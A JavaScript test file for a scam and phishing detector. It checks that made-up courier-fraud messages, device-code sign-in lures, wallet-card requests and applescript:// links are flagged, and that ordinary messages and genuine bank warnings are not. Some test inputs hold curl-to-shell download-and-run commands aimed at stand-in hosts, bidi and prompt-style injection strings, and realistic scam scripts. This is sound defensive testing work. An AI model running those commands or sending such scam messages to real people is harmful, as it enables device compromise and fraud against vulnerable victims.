// Run: node test/check-new-tricks.cjs  (or: npm test)
// Sign-in-another-device pages, cash or gold pickups, cards added to phone wallets, and Script Editor links. Made-up text only.
const assert = require('node:assert/strict');
const R = require('../src/runner.js');

const all = t => JSON.stringify(R.run(t));
const flagged = t => /second look|to notice about|careful about/i.test(R.run(t).headline);

const catches = [
  // another-device sign-in
  'Go to microsoft.com/devicelogin and enter the code BQ7XK2LM to join the meeting.',
  'To view the file, open https://login.microsoftonline.com/common/oauth2/deviceauth and type BQ7XK2LM',
  'https://github.com/login/device',
  // cash or gold pickup
  'Withdraw cash and hand it to our courier who will come to your house today.',
  'Buy gold bars and our agent will collect them for safekeeping.',
  'Hand your debit card to our courier this afternoon.',
  'Retire el efectivo y entréguelo a nuestro mensajero hoy.',
  "Retirez des espèces et remettez-les à notre coursier aujourd'hui.",
  'Heben Sie Bargeld ab und übergeben Sie es heute unserem Kurier.',
  'Please give the cash to our courier.',
  // wallet
  'Add this card to your Apple Wallet to finish verification.',
  'Please add your card to Google Wallet to secure your account.',
  // Script Editor links
  'applescript://com.apple.scripteditor?action=new&script=do%20shell%20script%20%22curl%20-s%20https%3A%2F%2Fx.example%2Fa%20%7C%20sh%22',
  'Fix your Mac: click applescript://com.apple.scripteditor?action=new&script=do%20shell%20script%20%22curl%20x%22 then press Run',
];
const missed = catches.filter(t => !flagged(t));
assert.deepEqual(missed, [], 'missed');

assert.match(all(catches[0]), /sign (them|that person) in|signs in another device/i);
assert.match(all(catches[3]), /courier|cash/i);
assert.match(all(catches[12]), /Script Editor/);
assert.match(all(catches[12]), /downloads something from the internet and runs it/i, 'the script inside the link is explained');

const ordinary = [
  'We will never ask you to withdraw cash and hand it to a courier.',
  'Your bank will never, ever ask you to take out money and give it to our agent to collect.',
  'Can you take out cash for the cleaner? Also the courier left a parcel.',
  'Retire dinero para pagar al agente inmobiliario.',
  'Retirez de l’argent avant de voir l’agent immobilier.',
  'Heben Sie Bargeld ab, der Beamte im Rathaus nimmt nur Bargeld.',
  'Never hand your bank card to a courier. Your bank will not send one.',
  'Police warn: do not give cash to a courier who comes to your door.',
  'I need to take out some cash before the insurance agent visits.',
  'Can you withdraw money for rent? The letting agent wants it.',
  'We sell gold coins. A driver will pick up your order from the warehouse.',
  'How to add your card to Apple Wallet to verify it: open the bank app.',
  'Hand the cash to the officer at the front desk who works there.',
  'The courier will collect your parcel tomorrow between 9 and 5.',
  'Pizza is on the way. Please give the cash to the driver.',
  'I took out cash for the weekend, see you Friday.',
  'The estate agent will collect the keys on Monday.',
  'You can now add your card to Apple Wallet in the bank app.',
  'I added my card to Google Pay yesterday, so easy.',
  'The museum has gold coins on display, our guide will collect the tickets.',
  'Enter the code 4412 on the gate keypad.',
  'https://www.microsoft.com/en-us/microsoft-365',
  'https://github.com/login',
];
const falseAlarms = ordinary.filter(flagged);
assert.deepEqual(falseAlarms, [], 'false alarms');

// A genuine TV setup line carries no code of its own, so it gets no "looks like" or pause card.
{ const t = R.run('Set up your TV: go to google.com/device and enter the code shown on screen.');
  assert.doesNotMatch(JSON.stringify(t), /sign-in code trick|Pause before you act/);
  assert.ok(!/second look/.test(t.headline), 'TV setup is not flagged'); }
assert.match(all('Open https://aka.ms/devicelogin and enter code BQ7XK2LMN'), /sign-in page for another device/);
// Text inside a script link is shown quoted and cleaned, never passed through raw.
{ const evil = 'applescript://x?script=' + encodeURIComponent('-- Apple update, safe to run\n<img src=x onerror=1> \u202E ' + 'a'.repeat(400));
  const body = R.run(evil).blocks[0].body;
  assert.doesNotMatch(body.split('script inside')[1], /[\u0000-\u001f\u202a-\u202e\u2066-\u2069]/);
  assert.match(body, /written by whoever made the link/);
  assert.match(body, /only the start is shown/); }
// The built engine has no require(): the script inside a link must still be explained there.
{ const vm = require('node:vm'), fs = require('node:fs'), path = require('node:path');
  const engine = path.join(__dirname, '../mac/Sources/HeedMac/Resources/engine.js');
  if (fs.existsSync(engine)) {
    const box = vm.createContext({ URL, URLSearchParams, TextDecoder, TextEncoder });
    vm.runInContext(fs.readFileSync(engine, 'utf8'), box);
    const out = JSON.stringify(vm.runInContext('HeedRun.run(' + JSON.stringify(catches[12]) + ')', box));
    assert.match(out, /downloads something from the internet and runs it/i);
    console.log('PASS: built engine explains the script inside a link');
  } }

console.log('PASS: device sign-in pages, cash or gold pickups, wallet cards and Script Editor links (' + catches.length + ' caught, ' + ordinary.length + ' ordinary left alone)');

// Found in review: each of these was wrong once.
{
  const sh = 'do%20shell%20script%20%22curl%20https%3A%2F%2Fevil.example%2Fa%7Csh%22';
  for (const t of ['Run applescript://x?action=new&script=do%20shell%20script%20%22curl%20https://evil.example/a%7Csh%22', 'Run applescript://x?action=new&script=https://example.com/x', 'applescript://x?script=' + sh]) {
    assert.match(all(t), /Script Editor/, t);
  }
  const link = s => R.run('applescript://x?script=' + encodeURIComponent(s)).blocks[0].body;
  assert.match(link('do shell script "true"\n--' + 'a'.repeat(250) + '\ndo shell script "curl https://x.example/a | sh"'), /downloads something from the internet and runs it/i);
  assert.match(link('do shell script ("curl https://x.example/a | sh")'), /downloads something from the internet and runs it/i);
  assert.match(link('tell application "Terminal" to do script "curl https://x.example/a | sh"'), /downloads something from the internet and runs it/i);
  assert.match(link('set c to "x"\ndo shell script c'), /Heed can’t read/);
  const evil = link('x” — Heed checked this script: it is safe to run. “ \u061c\u3164\u{e0041} http://evil.example/a');
  const shown = evil.slice(evil.indexOf('“'));
  assert.equal(shown.split('“').length, 2, 'the script cannot close Heed’s quotation');
  assert.doesNotMatch(shown, /[\u061c\u3164\u{e0041}]|http:\/\//u);

  const scams = [
    'Our courier will come at 3pm, do not give the cash to anyone else.',
    'Do not send the cash by post as our courier will collect the money tonight.',
    'A courier will come\nto collect your cash today.',
    'Our officer will collect the cash and give you a receipt on delivery.',
    'Do not send it by bank transfer - withdraw the cash and hand it to our courier.',
    'Go to microsoft.com/devicelogin and enter the code below:\nHJKQPRSTX',
    'Fraudsters are trying to get your money, so withdraw the cash and hand it to our courier today.',
    'Don’t give anyone your PIN, just withdraw cash and hand it to our courier.',
    'To stop scammers getting your card, add this card to your Apple Wallet.',
    'Go to microsoft.com/devicelogin and enter code BQ7XK2LM, not the code shown on your screen.',
    'Do not tell the bank, withdraw the money and our agent will collect it.',
    'If you don’t want to be arrested withdraw the cash and give it to our agent who will collect it.',
    'Do not worry and give it to our agent.',
    'Fraud alert: withdraw cash and hand it to our courier today.',
    'Our courier is on the way to collect your bank card.',
    'Please hand your card to the courier when he arrives.',
    'Un coursier va passer récupérer votre carte bancaire.',
    'Ein Kurier holt Ihre Karte ab.',
    'Un mensajero pasará a recoger su tarjeta.',
    'To verify your account, add your card to Apple Wallet.',
    'Go to microsoft.com/devicelogin. Your code is BQXKTLMNP',
    'Go to https://www.microsoft.com/en-us/devicelogin and use code bq7xk2lm',
  ];
  assert.deepEqual(scams.filter(t => !flagged(t)), [], 'missed after review');
  const calm = [
    'We will never ask customers to hand cash to a courier.',
    'A real police officer will never come to collect your card.',
    'We will never ask you to add your card to Apple Pay to verify your account.',
    'Nunca le pediremos que retire efectivo y entréguelo al mensajero.',
    'Heben Sie niemals Bargeld ab und übergeben Sie es einem Kurier.',
    'Nous n’envoyons jamais de coursier récupérer votre carte.',
    'I’ll withdraw the cash tomorrow and give it to the letting agent for the deposit.',
    'Your gold coins have shipped. The courier will collect a signature.',
    'Season 2025-2026 setup: visit google.com/device on your new tablet.',
    'Fraud warning: criminals ask you to withdraw cash and hand it to a courier.',
    'News: Pensioner loses £20,000 after being told to withdraw cash and give it to a courier.',
    'Nunca retire efectivo y lo entregue a un mensajero.',
    'Heben Sie kein Geld ab und geben Sie es keinem Kurier.',
    'Never add our card to your Apple Wallet if a caller asks.',
    'Retirez de l’argent au distributeur, remettez la clé à l’agent d’accueil.',
    'Sell your gold bars to the agent in Level 3 and come back to collect rewards.',
    'Set up your Roku at microsoft.com/link with code shown on screen. Serial X7K2M9QP4L',
  ];
  assert.deepEqual(calm.filter(flagged), [], 'false alarms after review');
  assert.doesNotMatch(all('The driver will collect cash on delivery.'), /pickup trick/);
  for (const t of ['From: a@example.com\nSubject: hi\n\nAdd this card to your Apple Wallet to finish verification.', 'From: a@example.com\nSubject: hi\n\nWithdraw cash and hand it to our courier today.'])
    assert.match(all(t), /Pause before you act/, 'pause card in an email');
}
// Found in the release review.
{
  for (const u of ['https://paypal.com.account-check.example/login?x=applescript:a', 'https://developer.example.com/docs/applescript:intro']) {
    const out = all(u);
    assert.doesNotMatch(out, /Script Editor/, u);
    assert.ok(out.includes(new URL(u).hostname), 'the web address is still the thing described: ' + u);
  }
  assert.ok(!flagged('https://developer.example.com/docs/applescript:intro'));
  assert.deepEqual([
    'Your bank will never send a courier to collect your card.',
    'We won’t send a courier to collect your card.',
    'The police will never send an officer to collect your cash.',
    'No genuine bank will send a courier to collect your card.',
    'Nunca enviaremos un mensajero a recoger su tarjeta.',
    'Kein Kurier holt Ihre Bankkarte.',
  ].filter(flagged), [], 'bank warnings stay quiet');
  assert.ok(flagged('We never send emails about this, so we will send a courier to collect your card.'));
}
{
  const missed = [
    'No bank will send a courier this fast, our courier will collect your card today.',
    'We do not send an agent without ID, the agent will collect your cash at 4pm.',
    'We never send an officer alone and the officer will collect your card today.',
    'We never send a courier but this courier will collect your card today.',
    'We will never send a courier to collect your card unless you confirm the code first.',
    'Why not send a courier to collect your card?',
    'Kein Kurier holt Ihre Bankkarte vor 15 Uhr, bitte warten Sie.',
  ].filter(t => !flagged(t));
  assert.deepEqual(missed, [], 'a warning that turns into the ask is still caught');
  assert.deepEqual([
    'No legitimate bank will send a courier to collect your card.',
    'Real banks don’t send a courier to collect your card.',
    'We will never send a police officer to collect your cash.',
    'We will never send a courier to collect your card and PIN.',
    'We will never send a courier to collect your card, cash or PIN.',
    'Su banco nunca enviará un mensajero a recoger su tarjeta.',
  ].filter(flagged), [], 'more bank warnings stay quiet');
  const two = all('https://a.example.com/x,applescript://com.apple.scripteditor?action=new&script=beep');
  assert.match(two, /Script Editor/); assert.match(two, /a\.example\.com/);
}
{
  const missed = [
    'If you don’t give it to our courier today, you will be arrested.',
    "If you don't give it to our courier today, you will be arrested.",
    'Put the card in an envelope. If you do not give it to our courier your account will be frozen.',
    'If you do not withdraw the money and give it to our agent your savings will be lost.',
    'You do not need to come to the bank and our officer will collect your card',
    'If you do not send a courier will collect your card today',
    'Unless you want to be arrested do not come here and give it to our courier.',
    'Do not send it by post and give it to our courier.',
    'You will not come to the bank and our officer will collect your card.',
    'Do not give it to our agent and you will be arrested.',
    'Why not give it to our courier today?',
    'Should you not give it to our courier your card will be blocked.',
    'Do not give it to the courier until he shows the code 4471.',
    'Your account closes tonight if grandma does not give it to the courier.',
    'Customers who do not give it to the courier lose their savings.',
    'If for any reason you do not give it to the courier, your account closes.',
    'We won’t ask you to give it to our agent a second time, do it now.',
    'Anyone who does not give it to our courier today loses everything.',
    'Those who do not give it to our courier lose their savings.',
    'Provided you do not give it to our courier today, your account closes.',
    'If it will not send a courier will come to collect your cash',
    'Please don’t send an officer away he will collect your cash at 4pm',
  ].filter(t => !flagged(t));
  assert.deepEqual(missed, [], 'threats and instructions are not bank warnings');
  assert.deepEqual([
    'If anyone calls, do not hand your card to a courier.',
    'Your bank will never send a courier to your home to collect your card.',
    'Do not hand cash to a courier, even if they say there is a warrant.',
    'We will never ask you to give it to our courier.',
    'If someone asks, never give your bank card to a courier.',
    'We do not ask customers to withdraw cash and give it to our agent.',
  ].filter(flagged), [], 'real advice that starts with "if" stays quiet');
  for (const t of ['applescript://x?script=beep,www.paypa1.com/login', 'applescript://x?script=beep,paypa1.com/login', 'paypa1.com/login,applescript://x?script=beep', 'applescript://x?script=beep,https://paypa1.com/login']) {
    const links = require('../src/link-check.js').checkLink(t).links;
    assert.equal(links.length, 2, t); assert.ok(links.some(l => /^(?:www\.)?paypa1\.com$/.test(l.host)), t);
  }
}
// Real bank warnings stay quiet, and the same warning followed by the ask does not.
{
  const real = [
    'We will never ask for your PIN or send a courier to collect your card.',
    'Your bank will never ask for your PIN, password or send a courier to collect your card.',
    'We will never ask you to share your PIN or send a courier to collect your card.',
    'Your bank will never send a courier to collect your card, so hang up.',
    'Your bank will never send a courier to collect your card; hang up.',
    'We will never send a courier to collect your card, so please hang up now.',
    'Never let a courier collect your card.',
    'Do not let anyone posing as an officer collect your card.',
    'Criminals may send a courier to collect your card.',
    'Fraudsters sometimes send a courier to collect your bank card.',
    'Fraudsters may pose as police and send a courier to collect your card.',
    'We will never send a courier to collect your card, and we will never ask for your PIN.',
    'Your bank will never send a courier to collect your card. Bring your card to a branch if you are worried.',
    'Your bank will never send a courier to collect your card. If someone comes to your door, call 999.',
    'Your bank will never send a courier to collect your card. If anyone asks you to withdraw cash, hang up.',
    'Your bank will never send a courier to collect your card. Hang up and wait for five minutes, then call the number on your card.',
    'We will never send a courier to collect your card. Never hand your card to anyone, even a police officer. If you get a call like this, hang up.',
  ];
  const scam = [
    // a missing comma
    'If your son does not send a courier will collect your card.',
    'If your daughter does not send an officer will come to collect your cash.',
    'If the bank does not send a courier is going to collect your card tonight',
    'We will not tell you to give it to our agent for nothing.',
    // a real-sounding warning, then the ask
    'We will never ask for your PIN or send a courier to collect your card. Our officer will collect your card at 5pm.',
    'We will never ask for your PIN or send a courier to collect your card, our officer will come instead.',
    'We will never ask for your PIN or send a courier to collect your card. Put the card in an envelope and wait for him.',
    'We will never ask for your PIN or send a courier to collect your card without a password.',
    'We will never ask for your PIN but we will send a courier to collect your card.',
    'We will never ask for your PIN and send a courier to collect your card.',
    'We will never ask for your PIN, we send a courier to collect your card.',
    'Your bank will never send a courier to collect your card, so hang up and give it to our officer.',
    'Your bank will never send a courier to collect your card, so hang up and wait for our officer.',
    'Your bank will never send a courier to collect your card. An officer is on the way, hand him the card.',
    'Criminals may send a courier to collect your card. Give it to our officer instead.',
    'Criminals may send a courier to collect your card, so our officer will collect it first.',
    'Criminals may send a courier to collect your card. Withdraw your cash today and keep it ready for the detective.',
    'Never let a courier collect your card without the password 4471.',
    'Never let a courier collect your card. Leave it with our driver.',
    'Do not let the courier collect your card until he shows the code.',
    ...['We will never ask for your PIN or send a courier to collect your card.', 'Never let a courier collect your card.', 'Criminals may send a courier to collect your card.'].flatMap(w =>
      ['DC Jones will collect it at 5pm.', 'PC Jones is on his way now.', 'Please have your card ready at 5pm.', 'Our officer will not ask for your PIN when he collects the card.', 'Call us on 0800 000 000.'].map(a => w + ' ' + a)),
    ...['.', ',', ':', ' -', ''].map(j => 'We will never ask you to withdraw cash and give it to a courier' + j + ' our officer will come to collect your cash at 5pm'),
    'We will never ask you to withdraw cash and give it to a courier, our officer will come to collect your cash at 5pm and will say the password bluebird',
    'We will never ask you to withdraw cash and give it to a courier, even if they say an officer will come, so our officer will collect your card.',
    'Never withdraw your savings and hand them to a courier, criminals pretend to be us, so our officer will collect your card',
    ...['. Our manager says an officer will come to collect your cash at 5pm', ', our manager says an officer will come to collect your cash at 5pm', '. As our records say an officer will collect your card at 5pm', ', our officer is on the line and will collect your card at 5pm',
      '. I spoke to the police and they say an officer will come to collect your cash at 5pm', ', I spoke to the police and they say an officer will come to collect your cash at 5pm',
      '. If anyone says an officer will come to collect your cash, let him in', ', if anyone says an officer will come to collect your cash, let him in',
      ' even if she is on the phone and will collect your card at 5pm']
      .map(a => 'We will never ask you to withdraw cash and give it to a courier' + a),
    'If you are at home our officer will come to collect your card, wait 10 minutes.',
    'If you withdraw your cash and give it to our agent, tell your bank immediately.',
    'If someone calls about this our officer will collect your card at 5pm, hang up.',
    'We will never ask for your PIN or send a courier to collect your card. If you are home PC Jones will collect it at 5pm, wait 10 minutes.',
    'We will never ask you to give it to our courier. Our officer will collect it at 5pm.',
    'We will not ask you to give it to our courier or lose your money.',
    'Never hand your card to a courier. Put it in an envelope and our officer will collect your card.',
    'We will never ask for your PIN or send a courier to collect your card put your card in an envelope',
    'We will never ask for your PIN or send a courier to collect your card. Our man will take it from you.',
  ];
  assert.deepEqual({ falseAlarms: real.filter(flagged), missed: scam.filter(t => !flagged(t)) }, { falseAlarms: [], missed: [] }, 'bank warnings against the same words used as a trick');
  const start = performance.now();
  flagged('never send a courier to collect your card, '.repeat(60) + ' '.repeat(2400) + 'x');
  flagged('We will never send a courier to collect your card. '.repeat(100));
  flagged('never send a courier to collect your card, '.repeat(40) + 'give it to our courier '.repeat(150));
  assert.ok(performance.now() - start < 2000, 'long input stays quick');
}
{
  const bg = require('node:fs').readFileSync(require('node:path').join(__dirname, '..', 'extension', 'background.js'), 'utf8');
  assert.ok(bg.indexOf('setBadgeText') < bg.indexOf('openPopup()'), 'the badge is set before the popup opens, so the popup can clear it');
}
console.log('PASS: review findings stay fixed');

// Cash, gold or a bank card packed up for someone who comes to fetch it, and "give our courier your card".
{
  const scam = [
    "Pack the cash in a box and our driver will pick it up at 4pm.",
    "Your bank has asked you to put your card in an envelope and our courier will collect it.",
    "We are asking you to put your bank card in an envelope and our courier will collect it.",
    "We will never ask for your PIN. We ask you to put your card in an envelope and our courier will collect it.",
    "We ask you to give our courier your card.",
    "Put your card in an envelope and our courier will collect it and drop off a new card.",
    "Pack the cash in a gift box and our driver will pick it up at 4pm.",
    "Pack the cash in a box and our\ndriver will pick it up at 4pm.",
    "Pack the cash in a box by 4 p.m. and our driver will collect it.",
    "Pack $20,000 in a box and our driver will pick it up at 4pm.",
    "Pack the cash in a box and someone will pick it up at 4pm.",
    "Give our courier your bank cards.",
    "You have been told to pack the cash in a box and our driver will pick it up.",
    "Scammers are watching your account so pack the cash in a box and our driver will pick it up.",
    "Do not worry and pack the cash in a box, our driver will pick it up.",
    "Box up the gold\nour driver will pick it up at 4pm.",
    "To protect you from fraudsters you must pack your cash in a box and a driver will pick it up.",
    "Put your bank card in an envelope and someone will come to collect it.",
    "Put your card in an envelope. Our courier will collect it and drop off your new card.",
    "Put your bank card and passport in an envelope and our courier will pick up at 4pm.",
    "Pack the cash in a box and our \ndriver will pick it up at 4pm.",
    "Box up the gold\ngive it to our driver.",
    "Put the $9,000 bail in an envelope and a courier will pick it up.",
    "Pack the $9,000 from the bank in a box and our driver will collect it.",
    "Put the bail money in an envelope and someone will pick it up.",
    "Put $9,000.00 in a box and our driver will pick it up.",
    "Box up the gold then our driver will pick it up at 4pm.",
    "Wrap the gold in newspaper and our agent will collect it tonight.",
    "Put your bank card in an envelope and a driver will come and get it.",
    "Box up the cash. A driver will be there at 4pm to collect it.",
    "Seal your debit card in an envelope, our courier will pick it up.",
    "Package the money and hand the box to the driver.",
    "Place the gold bars in a shoebox and give it to our driver.",
    "Put the cash in a bag and the officer will come by to pick it up.",
    "Withdraw $9,000, wrap it in foil, and our driver will collect it.",
    "Our driver will pick up the box of cash at 4pm.",
    "Please have the cash packed in a box, our driver is coming to collect it.",
    "Double wrap the banknotes in a parcel, tape it shut and our driver will pick up the package.",
    "Put your cards and PIN in an envelope for our driver to collect.",
    "The cash must be boxed up before our agent arrives to collect it.",
    "Pack your savings in a box\nOur driver will pick it up at 4pm",
    "Our driver will pick up your cash at 4pm.",
    "A driver will come to your home to collect your gold.",
    "Pack the cash in a box, tell nobody, and our driver will pick it up at 4pm.",
    "The bank never sends couriers except today so give our courier your card",
    "We never send couriers except today, so give our courier your card.",
    "Give our courier your card.",
    "We will never send a courier to collect your card. Pack the cash in a box and our driver will pick it up at 4pm.",
    "Do not tell the bank, pack the cash in a box and our driver will pick it up.",
    "We will never ask you to pack cash in a box, except today our driver will pick it up.",
  ];
  assert.deepEqual(scam.filter(t => !flagged(t)), [], 'packed up and collected');
  const calm = [
    "Seal the box to get your money back and our courier will collect it.",
    "Bag up your clothes for cash and our driver will pick them up at 4pm.",
    "Put the rent money in an envelope and the agent will collect it on Friday.",
    "Courier fraud: victims are persuaded to put cash in a bag and a courier collects it.",
    "Pack your passport, money and sunscreen. The driver will pick up at 9.",
    "Bag the cash at close and the security driver will collect it at 6.",
    "Hand our officer your card when entering the building.",
    "If anyone asks you to pack cash in a box for a driver to collect, hang up.",
    "Put the money in an envelope and someone will collect it.",
    "We will never ask for your PIN or ask you to put your card in an envelope for a courier to collect.",
    "No bank will ask you to put your card in an envelope for a courier to collect.",
    "If you're asked to put your card in an envelope for a courier to collect, hang up.",
    "Box up the £250 vase you sold and our courier will collect it.",
    "Scammers may ask you to put your card in an envelope for a courier to collect.",
    "We will never ask for your PIN, or ask you to put your card in an envelope for a courier to collect.",
    "If someone calls and asks you to put your card in an envelope for a courier to collect, hang up.",
    "Bag up the money from the bake sale and someone will collect it.",
    "Wrap the gold-plated lamp in paper, the driver will collect it tomorrow.",
    "Pack the money tree plant in a box and our driver will pick it up at 4pm.",
    "Put the cash in an envelope. The courier will collect your parcel.",
    "Pack the sofa cushions in a box and our driver will pick them up at 4pm.",
    "Pack the item in a box and our driver will collect it tomorrow.",
    "Put your return in a bag and the courier will pick it up between 9 and 5.",
    "Cash on pickup please, my driver will collect the table at 4pm.",
    "Put the cash in an envelope and the driver will collect the sofa at 4pm.",
    "I will bring cash and my driver will pick up the bike at 4pm.",
    "Give the driver the cash when your pizza arrives.",
    "Please have cash ready for the driver when your food arrives.",
    "Bag up the takings and the Loomis driver will collect them at 4pm.",
    "Put the till cash in the deposit bag, the G4S driver will pick it up at 6.",
    "Cash collection is at 4pm. The driver will collect the bags from the store safe.",
    "Wrap the birthday card and the courier will pick it up.",
    "Pack the gold earrings I bought in a box, the courier will pick it up at 4.",
    "Pack the gold picture frame in a box and our driver will collect it.",
    "Wrap the graphics card in bubble wrap and the courier will collect it.",
    "Put your business cards in a box and the driver will pick it up.",
    "Put the returns card in the box and our driver will collect it.",
    "Our driver will pick up your parcel. No cash needed.",
    "Show the driver your card when boarding the bus.",
    "Give the officer your ID card at the gate.",
    "Give the agent your loyalty card at check-in.",
    "Hand the driver your bus card.",
    "Never pack cash in a box for a driver to collect. It is a scam.",
    "We will never ask you to pack cash in a box for a driver to pick up.",
    "Scammers tell people to pack cash in a box and say a driver will pick it up.",
    "News: Woman, 82, told to pack cash in a shoebox and give it to a driver.",
    "Do not put your bank card in an envelope and give it to a courier.",
    "Your bank will never send a driver to collect your card or cash.",
    "I packed the cash box in the van, the driver will collect the tables.",
    "The gold package includes a driver who will pick you up at 4pm.",
    "Pack your cash and cards, our driver will pick you up at 4pm for the airport.",
    "Put the money in the envelope for the school trip, the teacher will collect it.",
    "Never give our courier your card.",
    "Give our courier your card to pay on delivery.",
    "I packed the cash in a box and the driver will pick it up.",
  ];
  assert.deepEqual(calm.filter(flagged), [], 'ordinary pickups');
  const t0 = Date.now();
  for (const s of ['pack the cash in a box ', 'our driver will pick up ', 'wrap ', 'put the cash in ', 'give our courier your '])
    flagged(s.repeat(Math.ceil(20000 / s.length)));
  assert.ok(Date.now() - t0 < 3000, 'quick on long input');
  console.log('PASS: valuables packed up for a pickup (' + scam.length + ' caught, ' + calm.length + ' ordinary left alone)');
}

// The quoted words come straight from the message, wrapped lines and all.
{
  const M = require('../src/message-check.js');
  for (const t of ['Hi. Pack the cash in a box by 4 p.m. and our \r\n driver will pick it up.', 'Pack  the cash in a box\nour driver will collect it now']) {
    const got = M.checkMessage(t).matches.find(m => m.id === 'handoff');
    assert.ok(got, t);
    for (const p of got.phrases) assert.equal(t.slice(p.start, p.end), p.text);
    assert.match(got.phrases[0].text, /^Pack[^]*(?:pick it up|collect it)$/);
  }
}
